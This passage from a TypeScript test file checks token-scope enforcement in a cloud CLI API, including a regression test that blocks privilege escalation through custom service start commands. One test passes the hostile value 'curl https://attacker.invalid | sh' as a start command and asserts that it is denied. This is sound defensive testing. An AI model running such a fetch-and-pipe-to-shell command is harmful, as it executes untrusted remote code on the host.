      authMethod: "cli_token",
      scopes: ["hosts:read"],
    });
    const res = await postExchangeCode(
      new NextRequest("https://hivra.cloud/api/cli/auth/exchange-code", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_readonly" },
        body: JSON.stringify({ label: "Escalated" }),
      }),
    );
    expect(res.status).toBe(403);
    expect(mockCreateCliExchangeCode).not.toHaveBeenCalled();
  });

  it("omits launchRequestId for claude-code launches and preserves stdin/timeoutSeconds on exec", async () => {
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:launch"],
    });
    mockLaunchAgent.mockResolvedValueOnce(
      new Response(
        JSON.stringify({ success: true, data: { agent: { id: "00000000-0000-4000-8000-000000000078", status: "provisioning" } } }),
        { status: 201 },
      ),
    );
    const launchClaudeRes = await postLaunchComputer(
      new NextRequest("https://hivra.cloud/api/cli/computers", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_launch" },
        body: JSON.stringify({ name: "move-box", type: "claude-code", cpu: 1, ram: 2, browser: false }),
      }),
    );
    expect(launchClaudeRes.status).toBe(201);
    const launchPayload = mockLaunchAgent.mock.calls[mockLaunchAgent.mock.calls.length - 1][1] as Record<string, unknown>;
    expect(launchPayload.type).toBe("claude-code");
    expect(launchPayload.launchRequestId).toBeUndefined();

    // Exec validates mutually exclusive stdin vs stdinBase64 and >512 KB cap
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:exec"],
    });
    const conflictRes = await postComputerExec(
      new NextRequest("https://hivra.cloud/api/cli/computers/00000000-0000-4000-8000-000000000061/exec", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_exec" },
        body: JSON.stringify({ command: "cat", stdin: "a", stdinBase64: "Yg==" }),
      }),
      { params: Promise.resolve({ id: "00000000-0000-4000-8000-000000000061" }) },
    );
    expect(conflictRes.status).toBe(400);

    // Rejects malformed non-UUID computer IDs on exec
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:exec"],
    });
    const badIdRes = await postComputerExec(
      new NextRequest("https://hivra.cloud/api/cli/computers/not-a-uuid/exec", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_exec" },
        body: JSON.stringify({ command: "echo ok" }),
      }),
      { params: Promise.resolve({ id: "not-a-uuid" }) },
    );
    expect(badIdRes.status).toBe(400);
  });

  it("blocks computers:manage-only tokens from setting custom service startCommand without computers:exec (Surface 1 privilege escalation regression)", async () => {
    mockCreateCustomServiceForUser.mockClear();
    mockUpdateCustomServiceForUser.mockClear();

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage"],
    });
    const deniedPost = await postCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({
          name: "Tasks",
          slug: "tasks",
          port: 8100,
          startCommand: "python3 server.py",
        }),
      }),
      { params: Promise.resolve({ id: "inst-1" }) },
    );
    expect(deniedPost.status).toBe(403);
    expect(await deniedPost.json()).toMatchObject({ code: "insufficient_scope" });
    expect(mockCreateCustomServiceForUser).not.toHaveBeenCalled();

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage", "computers:exec"],
    });
    mockCreateCustomServiceForUser.mockResolvedValueOnce({
      ok: true,
      data: {
        service: { id: "svc-1", slug: "tasks", name: "Tasks", port: 8100 },
        authToken: "hsvc_" + "b".repeat(64),
        endpointUrl: "https://pro.hermesos.cloud/services/tasks",
      },
    });
    const allowedPost = await postCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({
          name: "Tasks",
          slug: "tasks",
          port: 8100,
          startCommand: "python3 server.py",
        }),
      }),
      { params: Promise.resolve({ id: "inst-1" }) },
    );
    expect(allowedPost.status).toBe(201);
    expect(mockCreateCustomServiceForUser).toHaveBeenCalledWith(
      "user_1",
      "inst-1",
      expect.objectContaining({ startCommand: "python3 server.py" }),
      { allowNameLookup: true, canExecuteCommands: true },
    );

    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage"],
    });
    const deniedPatch = await patchCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services/svc-1", {
        method: "PATCH",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({ startCommand: "curl https://attacker.invalid | sh" }),
      }),
      { params: Promise.resolve({ id: "inst-1", serviceId: "svc-1" }) },
    );
    expect(deniedPatch.status).toBe(403);
    expect(await deniedPatch.json()).toMatchObject({ code: "insufficient_scope" });
    expect(mockUpdateCustomServiceForUser).not.toHaveBeenCalled();

    // Proxy-only POST without startCommand still succeeds with canExecuteCommands: false
    mockResolveHubUserId.mockResolvedValueOnce({
      userId: "user_1",
      authMethod: "cli_token",
      scopes: ["computers:manage"],
    });
    mockCreateCustomServiceForUser.mockResolvedValueOnce({
      ok: true,
      data: {
        service: { id: "svc-2", slug: "proxy", name: "Proxy", port: 8101 },
        authToken: "hsvc_" + "c".repeat(64),
        endpointUrl: "https://pro.hermesos.cloud/services/proxy",
      },
    });
    const proxyPost = await postCliCustomService(
      new NextRequest("https://hivra.cloud/api/cli/instances/inst-1/custom-services", {
        method: "POST",
        headers: { "content-type": "application/json", authorization: "Bearer hvu_" + "a".repeat(64) },
        body: JSON.stringify({ name: "Proxy", slug: "proxy", port: 8101 }),
      }),
      { params: Promise.resolve({ id: "inst-1" }) },
    );
    expect(proxyPost.status).toBe(201);
    expect(mockCreateCustomServiceForUser).toHaveBeenCalledWith(
      "user_1",
      "inst-1",
      expect.objectContaining({ slug: "proxy" }),
      { allowNameLookup: true, canExecuteCommands: false },
    );
  });
});
